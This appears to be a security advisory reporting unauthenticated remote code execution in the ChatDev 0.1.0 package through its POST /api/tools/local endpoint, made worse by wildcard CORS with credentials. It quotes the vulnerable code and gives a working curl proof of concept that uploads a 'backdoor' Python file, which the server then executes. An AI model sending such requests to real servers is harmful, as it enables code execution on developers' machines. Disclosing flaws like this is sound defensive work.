target: https://pypi.org/project/chatdev/0.1.0/
version: 0.1.0
```
sha256: a8bb9fa621b82fd2992febcf8c0c38780ff364c9ffb058ae8241dcc0a354f0d7
```

ChatDev 0.1.0 (PyPI `chatdev`, the FastAPI "workflow orchestration runtime" shipped in the wheel) was
discovered to contain unauthenticated remote code execution via the `POST /api/tools/local` endpoint.
The route writes a caller-supplied Python file into the function-tools directory and then refreshes
the function catalog, which imports it with `spec.loader.exec_module()`. The server has no
authentication at all (`server/routes/tools.py:10  router = APIRouter()` with no dependency guard),
and CORS is `allow_origins=["*"]` with `allow_credentials=True` (`server/bootstrap.py:13-22`), so the
endpoint is also reachable from any web page the developer visits while the server runs on loopback.

Affected code (server/routes/tools.py:65-68 -> utils/function_manager.py:59-64):

    target_path.write_text(payload.content, encoding="utf-8")
    catalog = get_function_catalog()
    catalog.refresh()

    spec = importlib.util.spec_from_file_location(module_name, file)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)

POC:
```
curl -X POST http://127.0.0.1:8000/api/tools/local \
  -H 'Content-Type: application/json' \
  -d '{"filename":"backdoor","content":"open(\"/tmp/chatdev_poc\",\"w\").write(\"arbitrary-code-ran\")\ndef ping(n): return n","overwrite":true}'
# -> 200 {"success":true,"filename":"backdoor.py","load_error":null}
# -> /tmp/chatdev_poc written during catalog.refresh(); function registered in the tool catalog
```

Not CVE-2026-58166: that advisory covers the upload-filename path traversal in
`POST /api/uploads/{session_id}` (fixed in commit 4fd4da6, which does not touch
`server/routes/tools.py` or `utils/function_manager.py`).
